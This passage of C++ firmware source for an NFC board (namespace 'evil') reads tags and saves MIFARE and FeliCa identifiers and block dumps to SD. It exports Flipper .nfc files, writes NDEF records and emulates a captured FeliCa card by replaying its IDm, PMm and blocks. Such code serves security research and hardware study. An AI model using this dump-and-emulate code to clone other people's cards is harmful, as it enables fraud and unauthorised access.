    snprintf(l, sizeof l, "PMm: %02X%02X%02X%02X%02X%02X%02X%02X",
             felicaPmm_[0], felicaPmm_[1], felicaPmm_[2], felicaPmm_[3],
             felicaPmm_[4], felicaPmm_[5], felicaPmm_[6], felicaPmm_[7]);
    d.text(lay::px(d, 10), lay::px(d, 33), l);
    d.setText(color::Yellow, color::Black, lay::body(d));
    if (felicaSc_ && felicaBlocksOk_ > 0) snprintf(l, sizeof l, "Sys: %04X  Blocks: %d", felicaSc_, felicaBlocksOk_);
    else if (felicaSc_)                    snprintf(l, sizeof l, "Sys: %04X", felicaSc_);
    else if (felicaBlocksOk_ > 0)          snprintf(l, sizeof l, "Sys: none  Blocks: %d", felicaBlocksOk_);
    else                                   snprintf(l, sizeof l, "Sys: none");
    d.text(lay::px(d, 10), lay::px(d, 47), l);
    d.setText(color::White, color::Black, lay::body(d));
    d.text(lay::px(d, 10), lay::px(d, 60), felicaTypeName(felicaSc_));
    d.setText(color::Cyan, color::Black, lay::body(d));
    d.text(lay::px(d, 10), lay::px(d, 78), "ENTER=Save  F=.nfc(Flipper)");
    d.text(lay::px(d, 10), lay::px(d, 91), "E = Emulate  BACK = Rescan");
    d.fillRect(0, H - lay::px(d, 14), W, lay::px(d, 14), 0x0841);
    d.setText(0x5AEB, 0x0841, lay::body(d));
    d.text(lay::px(d, 4), H - lay::px(d, 12), "NFC-F (JIS 6319-4) 212k");
    d.flush();
  }

  void drawNoHat(Context& ctx) {
    Display& d = ctx.display;
    d.clear(color::Black);
    d.setText(0xFC00, color::Black, lay::body(d)); d.text(lay::px(d, 6), lay::px(d, 20), "No Cap NFC HAT");
    d.setText(color::White, color::Black, lay::body(d)); d.text(lay::px(d, 6), lay::px(d, 40), "ST25R3916 not detected");
    d.setText(color::Green, color::Black, lay::body(d)); d.text(lay::px(d, 6), lay::px(d, 64), "BACK=exit");
    d.flush();
  }

  void drawDefer(Context& ctx) {
    Display& d = ctx.display;
    d.clear(color::Black);
    d.fillRect(0, 0, W, lay::px(d, 14), 0x0841);
    d.setText(0xFC00, 0x0841, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 3), kLabels[sel_]);
    d.setText(color::White, color::Black, lay::body(d));
    d.text(lay::px(d, 8), lay::px(d, 40), "Mode port: follow-up pass");
    d.setText(color::DarkGray, color::Black, lay::body(d));
    d.text(lay::px(d, 8), lay::px(d, 58), "driver + Read Tag are live");
    d.setText(color::Green, color::Black, lay::body(d)); d.text(lay::px(d, 8), lay::px(d, 100), "BACK");
    d.flush();
  }

  void drawWrite(Context& ctx, const char* title, const char* hint) {
    using namespace nfc_hat;
    Display& d = ctx.display; d.clear(color::Black);
    d.fillRect(0, 0, W, lay::px(d, 14), 0x0841); d.setText(0xFC00, 0x0841, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 3), title);
    d.setText(color::White, color::Black, lay::body(d)); d.text(lay::px(d, 6), lay::px(d, 36), hint);
    d.setText(color::DarkGray, color::Black, lay::body(d)); d.text(lay::px(d, 4), H - lay::px(d, 12), "SELECT=go  BACK=menu");
    d.flush();
  }
  void writeMsg(Context& ctx, const char* msg) {
    Display& d = ctx.display; d.fillRect(0, lay::px(d, 60), W, lay::px(d, 20), color::Black);
    d.setText(color::Green, color::Black, lay::body(d)); d.text(lay::px(d, 6), lay::px(d, 64), msg); d.flush();
  }
  // Blocking on-screen text entry (V1 ndef_kbd_input ino:51261). Returns true on
  // ENTER with a non-empty buffer, false on BACK at an empty field. Toggles the
  // board's text mode so punctuation ('.', '/', ':') types instead of navigating.
  bool kbdInput(Context& ctx, const char* prompt, char* buf, int maxlen, bool mask, const char* preset) {
    Display& d = ctx.display;
    int pos = 0; buf[0] = 0;
    if (preset) { strncpy(buf, preset, maxlen - 1); buf[maxlen - 1] = 0; pos = strlen(buf); }
    board().input->setTextMode(true);
    bool result = false;
    bool redraw = true;
    for (;;) {
      if (redraw) {
        d.clear(color::Black); d.fillRect(0, 0, W, lay::px(d, 14), 0x0841);
        d.setText(0xFC00, 0x0841, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 3), prompt);
        String shown; for (int i = 0; i < pos; i++) shown += mask ? '*' : buf[i]; shown += "_";
        d.setText(color::Green, color::Black, lay::body(d)); d.text(lay::px(d, 4), lay::px(d, 22), shown.c_str());
        d.fillRect(0, H - lay::px(d, 14), W, lay::px(d, 14), 0x0841);
        char fb[40]; snprintf(fb, sizeof fb, "ENTER=ok  DEL=back  len:%d", pos);
        d.setText(0x5AEB, 0x0841, lay::body(d)); d.text(lay::px(d, 4), H - lay::px(d, 12), fb); d.flush(); redraw = false;
      }
      board().input->update();
      Nav n = board().input->next();
      if (n == Nav::SELECT) { result = pos > 0; break; }
      if (n == Nav::BACK)   { if (pos > 0) { buf[--pos] = 0; redraw = true; continue; } result = false; break; }
      char c = board().input->nextChar();
      if (c == '\b') { if (pos > 0) { buf[--pos] = 0; redraw = true; } }
      else if (c >= ' ' && c <= '~' && pos < maxlen - 1) { buf[pos++] = c; buf[pos] = 0; redraw = true; }
      delay(10);
    }
    board().input->setTextMode(false);
    return result;
  }

  // Robust NDEF write + read-back verify (V1 nfc_write_ndef_verified ino:51229):
  // CC sized to the tag, then page-by-page WRITE + READ compare with a progress
  // bar. false on capacity overflow or a page that will not verify.
  bool writeNdefVerified(Display& d, const uint8_t* tlv, int tlv_len, int last_page) {
    using namespace nfc_hat;
    const int W = d.width();
    uint8_t cc[4] = {0xE1, 0x10, 0x06, 0x00};
    if (last_page >= 4) cc[2] = (uint8_t)(((last_page - 3) * 4) / 8);
    if (!ul_write_page(3, cc)) return false;
    int pages = (tlv_len + 3) / 4;
    for (int i = 0; i < pages; i++) {
      int page = 4 + i; if (page > last_page) return false;
      uint8_t pd[4] = {0, 0, 0, 0}; int rem = tlv_len - i * 4; memcpy(pd, tlv + i * 4, rem < 4 ? rem : 4);
      bool ok = false;
      for (int t = 0; t < 3 && !ok; t++) {
        if (ul_write_page((uint8_t)page, pd)) {
          uint8_t rc[2] = {0x30, (uint8_t)page}; int rx; uint8_t* r = transceive(rc, 2, &rx, 100);
          if (r && rx >= 4 && memcmp(r, pd, 4) == 0) ok = true;
        }
      }
      if (!ok) return false;
      if ((i & 0x03) == 0 || i == pages - 1) {
        d.fillRect(10, 70, W - 20, 8, 0x2104); d.fillRect(10, 70, (i + 1) * (W - 20) / pages, 8, color::Green);
        char l[24]; snprintf(l, sizeof l, "page %d/%d", i + 1, pages);
        d.setText(color::Green, color::Black, 1.0f); d.text(10, 82, l); d.flush();
      }
    }
    return true;
  }

  // Write NDEF (V1 mode 4 ino:53840): record-type picker (URL/Text/WiFi/Tel/Email/
  // SMS/vCard/Android app) -> field entry -> encode -> wrap TLV -> wait for an
  // NTAG/Ultralight (SAK 0x00/0x04), size to capacity, write + verify. Blocking.
  Tick modeWriteNdef(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    static const char* nd_items[8] = {"URL", "Text", "WiFi", "Tel", "Email", "SMS", "Contact (vCard)", "Android app"};
    int nsel = 0, picked = -1; bool draw = true;
    while (picked < 0) {
      if (draw) {
        d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
        d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Write NDEF - type");
        for (int i = 0; i < 8; i++) {
          d.setText(i == nsel ? color::Green : 0x03E0, color::Black, 1.0f);
          String row = (i == nsel ? "> " : "  "); row += nd_items[i]; d.text(6, 18 + i * 14, row.c_str());
        }
        d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f); d.text(4, H - 12, ";/. ENT=ok BACK=menu");
        d.flush(); draw = false;
      }
      board().input->update(); Nav n = board().input->next();
      if (n == Nav::BACK) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
      if (n == Nav::UP)   { nsel = (nsel + 7) % 8; draw = true; }
      if (n == Nav::DOWN) { nsel = (nsel + 1) % 8; draw = true; }
      if (n == Nav::SELECT) picked = nsel;
      delay(10);
    }
    uint8_t rec[256]; int rec_len = 0; char f1[128], f2[128], tmp[144];
    if (picked == 0)      { if (!kbdInput(ctx, "Enter URL", f1, sizeof f1, false, "https://")) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; } rec_len = ndef_encode_url(f1, rec, sizeof rec); }
    else if (picked == 1) { if (!kbdInput(ctx, "Enter text", f1, sizeof f1, false, nullptr)) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; } rec_len = ndef_encode_text(f1, rec, sizeof rec); }
    else if (picked == 2) { if (!kbdInput(ctx, "WiFi SSID", f1, sizeof f1, false, nullptr)) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
                            if (!kbdInput(ctx, "WiFi pass (empty=open)", f2, sizeof f2, true, nullptr)) f2[0] = 0; rec_len = ndef_encode_wifi(f1, f2, rec, sizeof rec); }
    else if (picked == 3) { if (!kbdInput(ctx, "Phone number", f1, sizeof f1, false, nullptr)) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; } snprintf(tmp, sizeof tmp, "tel:%s", f1); rec_len = ndef_encode_url(tmp, rec, sizeof rec); }
    else if (picked == 4) { if (!kbdInput(ctx, "Email address", f1, sizeof f1, false, nullptr)) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; } snprintf(tmp, sizeof tmp, "mailto:%s", f1); rec_len = ndef_encode_url(tmp, rec, sizeof rec); }
    else if (picked == 5) { if (!kbdInput(ctx, "SMS number", f1, sizeof f1, false, nullptr)) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; } snprintf(tmp, sizeof tmp, "sms:%s", f1); rec_len = ndef_encode_url(tmp, rec, sizeof rec); }
    else if (picked == 6) { if (!kbdInput(ctx, "Contact name", f1, sizeof f1, false, nullptr)) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
                            if (!kbdInput(ctx, "Contact phone", f2, sizeof f2, false, nullptr)) f2[0] = 0; rec_len = ndef_encode_vcard(f1, f2, rec, sizeof rec); }
    else                  { if (!kbdInput(ctx, "App package", f1, sizeof f1, false, "com.")) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; } rec_len = ndef_encode_aar(f1, rec, sizeof rec); }

    if (rec_len <= 0) {
      d.clear(color::Black); d.setText(color::Red, color::Black, 1.0f); d.text(10, 50, "Encode failed (too big?)");
      d.flush(); delay(2000); state_ = MENU; dirty_ = true; return Tick::CONTINUE;
    }
    uint8_t tlv[280]; int tlv_len = ndef_wrap_tlv(rec, rec_len, tlv, sizeof tlv);
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
    d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Write NDEF");
    d.setText(color::Yellow, color::Black, 1.0f); d.text(16, 50, "Place NTAG/Ultralight...");
    d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f); d.text(4, H - 12, "BACK=cancel"); d.flush();
    while (true) {
      board().input->update(); if (board().input->next() == Nav::BACK) break;
      CardInfo card = activate();
      if (card.valid && (card.sak == 0x00 || card.sak == 0x04)) {
        int last_page = 15; int cap = ntag_capacity(&last_page);
        d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
        d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Write NDEF");
        char l[40]; d.setText(color::Cyan, color::Black, 1.0f);
        snprintf(l, sizeof l, "Tag cap: %d B", cap); d.text(10, 24, l);
        snprintf(l, sizeof l, "NDEF: %d B (%d pages)", tlv_len, (tlv_len + 3) / 4); d.text(10, 40, l); d.flush();
        bool ok = (tlv_len <= cap) && writeNdefVerified(d, tlv, tlv_len, last_page);
        d.clear(color::Black);
        if (ok) { d.setText(color::Green, color::Black, 1.0f); d.text(10, 50, "NDEF written + verified!"); }
        else if (tlv_len > cap) { d.setText(color::Red, color::Black, 1.0f); d.text(10, 45, "Too big for this tag!");
          snprintf(l, sizeof l, "%d > %d bytes", tlv_len, cap); d.text(10, 62, l); }
        else { d.setText(color::Red, color::Black, 1.0f); d.text(10, 50, "Write/verify failed!"); }
        d.setText(0x5AEB, color::Black, 1.0f); d.text(10, 80, "BACK=menu"); d.flush();
        while (true) { board().input->update(); if (board().input->next() == Nav::BACK) break; delay(10); }
        break;
      }
      delay(200);
    }
    cmd(NFC_CMD_STOP_ALL); state_ = MENU; dirty_ = true; return Tick::CONTINUE;
  }

  // ENTER=Save, byte-faithful to V1 (ino:53216-53264): write a per-tag file
  // /evil/nfc/tag_XXXXXXXX.txt with UID / ATQA: / SAK: / Type: lines and, for a
  // MIFARE Classic, every non-empty "Block n: .." hex line; show the "Saved!"
  // confirmation (filename + sector/block count) for 1.5 s, then rescan.
  void saveTag(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    // Release the NFC chip's field before touching the shared-SPI SD.
    cmd(NFC_CMD_STOP_ALL);
    char fname[64];
    snprintf(fname, sizeof fname, "/evil/nfc/tag_%02X%02X%02X%02X.txt",
             card_.uid[0], card_.uid[1], card_.uid[2], card_.uid[3]);
    String out = "UID:"; char h[8];
    for (int i = 0; i < card_.uid_len; i++) { snprintf(h, sizeof h, " %02X", card_.uid[i]); out += h; }
    out += "\n";
    snprintf(h, sizeof h, "%04X", card_.atqa); out += "ATQA: "; out += h; out += "\n";
    snprintf(h, sizeof h, "%02X", card_.sak);  out += "SAK: ";  out += h; out += "\n";
    out += "Type: "; out += typeName(card_); out += "\n";
    bool cls = isClassic(card_.sak);
    int total_blocks = cls ? mfCardSectors_ * 4 : 0;
    for (int bb = 0; bb < total_blocks && bb < 256; bb++) {
      bool has = (bb == 0);
      for (int j = 0; j < 16 && !has; j++) if (mfBlocks_[bb][j]) has = true;
      if (has) {
        char line[80]; int pos = snprintf(line, sizeof line, "Block %d:", bb);
        for (int j = 0; j < 16; j++) pos += snprintf(line + pos, sizeof(line) - pos, " %02X", mfBlocks_[bb][j]);
        out += line; out += "\n";
      }
    }
    bool ok = storage().writeText(fname, out);
    d.clear(color::Black);
    d.setText(ok ? color::Green : color::Red, color::Black, 1.0f);
    d.text(10, 50, ok ? "Saved!" : "SD save failed");
    if (ok) {
      d.text(10, 65, fname);
      if (cls) { char l[48]; snprintf(l, sizeof l, "%d sectors, %d blocks", mfSectorsOk_, total_blocks); d.text(10, 80, l); }
    }
    d.flush();
    delay(1500);
    state_ = READ; readPollDiv_ = 0; dirty_ = true;   // V1 goto read_scan_again
  }

  // Save a detected FeliCa (NFC-F) card's IDm, PMm, and System Code to /evil/nfc/.
  void saveFelicaTag(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    cmd(NFC_CMD_STOP_ALL);   // release the RF field before touching shared-SPI SD
    char fname[64];
    snprintf(fname, sizeof fname, "/evil/nfc/felica_%02X%02X%02X%02X%02X%02X%02X%02X.txt",
             felicaIdm_[0], felicaIdm_[1], felicaIdm_[2], felicaIdm_[3],
             felicaIdm_[4], felicaIdm_[5], felicaIdm_[6], felicaIdm_[7]);
    char line[64];
    String out = "Tech: FeliCa (NFC-F)\n";
    snprintf(line, sizeof line, "IDm: %02X %02X %02X %02X %02X %02X %02X %02X\n",
             felicaIdm_[0], felicaIdm_[1], felicaIdm_[2], felicaIdm_[3],
             felicaIdm_[4], felicaIdm_[5], felicaIdm_[6], felicaIdm_[7]);
    out += line;
    snprintf(line, sizeof line, "PMm: %02X %02X %02X %02X %02X %02X %02X %02X\n",
             felicaPmm_[0], felicaPmm_[1], felicaPmm_[2], felicaPmm_[3],
             felicaPmm_[4], felicaPmm_[5], felicaPmm_[6], felicaPmm_[7]);
    out += line;
    if (felicaSc_) snprintf(line, sizeof line, "System Code: %04X\n", felicaSc_);
    else           snprintf(line, sizeof line, "System Code: none\n");
    out += line;
    out += "Type: "; out += felicaTypeName(felicaSc_); out += "\n";
    for (int i = 0; i < FELICA_LITES_MAX_BLOCKS; i++) {
      if (!felicaBlocks_[i].valid) continue;
      char bl[80];
      int p = snprintf(bl, sizeof(bl), "Block %02X:", felicaBlocks_[i].addr);
      for (int j = 0; j < 16; j++) p += snprintf(bl + p, sizeof(bl) - p, " %02X", felicaBlocks_[i].data[j]);
      out += bl; out += "\n";
    }
    bool ok = storage().writeText(fname, out);
    d.clear(color::Black);
    d.setText(ok ? color::Green : color::Red, color::Black, 1.0f);
    d.text(10, 50, ok ? "Saved!" : "SD save failed");
    if (ok) {
      d.text(10, 65, fname);
      if (felicaBlocksOk_ > 0) {
        char bl[32]; snprintf(bl, sizeof(bl), "%d blocks saved", felicaBlocksOk_);
        d.text(10, 80, bl);
      }
    }
    d.flush();
    delay(1500);
    state_ = READ; readPollDiv_ = 0; dirty_ = true;
  }

  // F=.nfc(Flipper) export for a detected FeliCa card: write to /evil/nfc/felica_<IDm>.nfc,
  // show the result for 1.5 s, and stay on the FeliCa analysis screen.
  void exportFlipperFelica(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    cmd(NFC_CMD_STOP_ALL);   // release the RF field before touching shared-SPI SD
    char path[64];
    snprintf(path, sizeof path, "/evil/nfc/felica_%02X%02X%02X%02X%02X%02X%02X%02X.nfc",
             felicaIdm_[0], felicaIdm_[1], felicaIdm_[2], felicaIdm_[3],
             felicaIdm_[4], felicaIdm_[5], felicaIdm_[6], felicaIdm_[7]);
    String s = flipperFelicaNfc(felicaIdm_, felicaPmm_, felicaSc_, felicaBlocks_, FELICA_LITES_MAX_BLOCKS);
    bool ok = storage().writeText(path, s);
    d.clear(color::Black);
    d.setText(ok ? color::Green : color::Red, color::Black, 1.0f);
    d.text(10, 45, ok ? "Saved .nfc (Flipper)" : ".nfc export failed");
    if (ok) {
      d.setText(color::Cyan, color::Black, 1.0f);
      d.text(10, 62, path);
      if (felicaBlocksOk_ > 0) {
        char bl[32];
        snprintf(bl, sizeof(bl), "%d/%d blocks", felicaBlocksOk_, FELICA_FLIPPER_BLOCKS);
        d.setText(color::Green, color::Black, 1.0f);
        d.text(10, 78, bl);
      }
    }
    d.flush();
    delay(1500);
    dirty_ = true;   // stay on FOUND_FELICA screen (matches exportFlipperFound)
  }

  // Emulate a FeliCa (NFC-F) tag in ST25R3916 passive-target mode for up to 120 s.
  // Hardware handles SENSF_REQ polling automatically; software answers Read Without
  // Encryption (0x06), Request Response (0x04), Request Service (0x02), and Request System Code (0x0C).
  void emulateFelica(Context& ctx, const uint8_t idm[8], const uint8_t pmm[8], uint16_t sc,
                     const nfc_hat::FelicaBlock* blocks, int nblocks, int validBlocks) {
    using namespace nfc_hat;
    Display& d = ctx.display;
    uint16_t sys = sc ? sc : 0x88B4;
    char l[48];
    d.clear(color::Black);
    d.fillRect(0, 0, W, lay::px(d, 14), 0x0841);
    d.setText(0xFC00, 0x0841, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 3), "Emulating FeliCa");
    d.setText(color::Green, color::Black, lay::body(d));
    snprintf(l, sizeof(l), "IDm: %02X%02X%02X%02X%02X%02X%02X%02X",
             idm[0], idm[1], idm[2], idm[3], idm[4], idm[5], idm[6], idm[7]);
    d.text(lay::px(d, 10), lay::px(d, 22), l);
    d.setText(color::Cyan, color::Black, lay::body(d));
    snprintf(l, sizeof(l), "Sys: %04X (%d blks)", sys, validBlocks);
    d.text(lay::px(d, 10), lay::px(d, 38), l);
    d.setText(color::Yellow, color::Black, lay::body(d));
    d.text(lay::px(d, 10), lay::px(d, 56), "Target mode active...");
    d.setText(color::White, color::Black, lay::body(d));
    d.text(lay::px(d, 10), lay::px(d, 74), "Polls: 0  Reads: 0");
    d.fillRect(0, H - lay::px(d, 14), W, lay::px(d, 14), 0x0841);
    d.setText(0x5AEB, 0x0841, lay::body(d)); d.text(lay::px(d, 4), H - lay::px(d, 12), "BACK=stop");
    d.flush();

    emul_felica_start(idm, pmm, sys);
    unsigned long deadline = millis() + 120000UL;
    uint32_t polls = 0, reads = 0, lastPolls = 0, lastReads = 0;
    uint8_t rx[260];

    while (millis() < deadline) {
      board().input->update();
      if (board().input->next() == Nav::BACK) break;

      uint8_t tmr = 0, tgt = 0;
      int n = emul_felica_poll(rx, sizeof(rx), 30, &tmr, &tgt);
      if (tgt & 0x08) polls++;                  // WU_F: hardware auto-answered SENSF_REQ

      if (n >= 2) {
        uint8_t cmd_code = rx[1];
        if (cmd_code == 0x06 && n >= 14 && memcmp(rx + 2, idm, 8) == 0) {
          // Read Without Encryption (0x06 -> 0x07)
          uint8_t num_svc = rx[10];
          int off = 11 + (int)num_svc * 2;
          if (num_svc >= 1 && num_svc <= 16 && off < n) {
            uint8_t num_blk = rx[off++];
            if (num_blk >= 1 && num_blk <= 12) {
              uint8_t resp[250];
              resp[0] = 0x07;
              memcpy(resp + 1, idm, 8);
              resp[9] = 0x00; resp[10] = 0x00;   // status flags OK
              resp[11] = num_blk;
              bool parsed = true;
              for (int bi = 0; bi < num_blk; bi++) {
                if (off >= n) { parsed = false; break; }
                uint16_t blk = 0xFFFF;
                if (rx[off] & 0x80) {            // 2-byte block list element
                  if (off + 1 >= n) { parsed = false; break; }
                  blk = rx[off + 1];
                  off += 2;
                } else {                         // 3-byte block list element
                  if (off + 2 >= n) { parsed = false; break; }
                  blk = (uint16_t)rx[off + 1] | ((uint16_t)rx[off + 2] << 8);
                  off += 3;
                }
                uint8_t* dst = resp + 12 + bi * 16;
                memset(dst, 0, 16);
                bool found = false;
                if (blk <= 0xFF) {
                  for (int k = 0; k < nblocks; k++) {
                    if (blocks[k].valid && blocks[k].addr == (uint8_t)blk) {
                      memcpy(dst, blocks[k].data, 16);
                      found = true;
                      break;
                    }
                  }
                  if (!found && blk == 0x85) { dst[0] = (uint8_t)(sys >> 8); dst[1] = (uint8_t)(sys & 0xFF); }
                  else if (!found && blk == 0x83) { memcpy(dst, idm, 8); memcpy(dst + 8, pmm, 8); }
                }
              }
              if (parsed) {
                emul_felica_tx(resp, 12 + (int)num_blk * 16);
                reads++;
              }
            }
          }
        } else if (cmd_code == 0x04 && n >= 10 && memcmp(rx + 2, idm, 8) == 0) {
          // Request Response (0x04 -> 0x05): report Mode 0
          uint8_t resp[10];
          resp[0] = 0x05; memcpy(resp + 1, idm, 8); resp[9] = 0x00;
          emul_felica_tx(resp, 10);
        } else if (cmd_code == 0x02 && n >= 13 && memcmp(rx + 2, idm, 8) == 0) {
          // Request Service (0x02 -> 0x03): advertise RO/RW Lite-S service codes
          uint8_t cnt = rx[10];
          if (cnt > 32) cnt = 32;
          uint8_t resp[10 + 64];
          resp[0] = 0x03; memcpy(resp + 1, idm, 8); resp[9] = cnt;
          int rlen = 10;
          for (int i = 0; i < cnt; i++) {
            int p = 11 + i * 2;
            if (p + 1 >= n) break;
            uint16_t svc = (uint16_t)rx[p] | ((uint16_t)rx[p + 1] << 8);
            if (svc == 0x0009 || svc == 0x000B) { resp[rlen++] = 0x00; resp[rlen++] = 0x00; }
            else                                { resp[rlen++] = 0xFF; resp[rlen++] = 0xFF; }
          }
          emul_felica_tx(resp, rlen);
        } else if (cmd_code == 0x0C && n >= 10 && memcmp(rx + 2, idm, 8) == 0) {
          // Request System Code (0x0C -> 0x0D)
          uint8_t resp[12];
          resp[0] = 0x0D; memcpy(resp + 1, idm, 8);
          resp[9] = 0x01; resp[10] = (uint8_t)(sys >> 8); resp[11] = (uint8_t)(sys & 0xFF);
          emul_felica_tx(resp, 12);
        } else if (cmd_code == 0x00 && n >= 6) {
          // Software fallback if SENSF_REQ arrives while already active
          uint16_t req_sc = (uint16_t)(((uint16_t)rx[2] << 8) | rx[3]);
          bool match = (req_sc == 0xFFFF) || (req_sc == sys) ||
                       ((req_sc & 0xFF00) == 0xFF00 && (req_sc & 0xFF) == (sys & 0xFF)) ||
                       ((req_sc & 0x00FF) == 0x00FF && (req_sc & 0xFF00) == (sys & 0xFF00));
          if (match) {
            uint8_t resp[19];
            resp[0] = 0x01; memcpy(resp + 1, idm, 8); memcpy(resp + 9, pmm, 8);
            int rlen = 17;
            if (rx[4] == 0x01)      { resp[17] = (uint8_t)(sys >> 8); resp[18] = (uint8_t)(sys & 0xFF); rlen = 19; }
            else if (rx[4] == 0x02) { resp[17] = 0x00; resp[18] = 0x00; rlen = 19; }
            emul_felica_tx(resp, rlen);
            polls++;
          }
        }
      }

      if (tmr & 0x08) {                         // EOF: external field dropped, re-arm listener
        cmd(NFC_CMD_GOTO_SENSE);
      }

      // Update screen counter only after RF handling/timeout so response timing stays fast.
      if (polls != lastPolls || reads != lastReads) {
        lastPolls = polls; lastReads = reads;
        d.fillRect(lay::px(d, 10), lay::px(d, 74), W - lay::px(d, 20), lay::px(d, 12), color::Black);
        d.setText(color::White, color::Black, lay::body(d));
        snprintf(l, sizeof(l), "Polls: %lu  Reads: %lu", (unsigned long)polls, (unsigned long)reads);
        d.text(lay::px(d, 10), lay::px(d, 74), l);
        d.flush();
      }
    }
    emul_felica_stop();
  }

  bool hatOk_ = false;
  bool dirty_ = true;
  State state_ = MENU;
  int  sel_ = 0, start_ = 0;
  nfc_hat::CardInfo card_ = {};
  uint8_t  felicaIdm_[8] = {0};
  uint8_t  felicaPmm_[8] = {0};
  uint16_t felicaSc_ = 0;
  nfc_hat::FelicaBlock felicaBlocks_[nfc_hat::FELICA_LITES_MAX_BLOCKS] = {};
  int      felicaBlocksOk_ = 0;
  uint8_t  readPollDiv_ = 0;
  // MIFARE read-all / UL state (big buffers heap-alloc on enter, free on exit)
  bool mfStarted_ = false;
  bool subDone_ = false;   // one-shot latch for VFB / ST25TB / Amiibo screens
  uint8_t (*mfBlocks_)[16] = nullptr;   // 256 blocks x 16
  int  mfSectorsOk_ = 0, mfSectorsTot_ = 0;
  int  mfCardSectors_ = 0;   // total sectors of the card last read (16/40/5) for the Read Tag analysis
  bool mfSaved_ = false;
  uint8_t* ulBuf_ = nullptr;            // 231 pages x 4
  int  ulPages_ = 0, ulNdefKind_ = 0;
  const char* ulTypeName_ = nullptr;   // exact UL/NTAG variant (ul_identify name, string literal) for Read Tag
  char ulNdef_[128] = {0};   // V1 ndef_content[128]; the found screen wraps up to 72 chars
  char input_[64] = {0};   // ctx.key text entry (Write NDEF URL)
};

inline constexpr const char* CapNfcModule::kLabels[];

}  // namespace evil
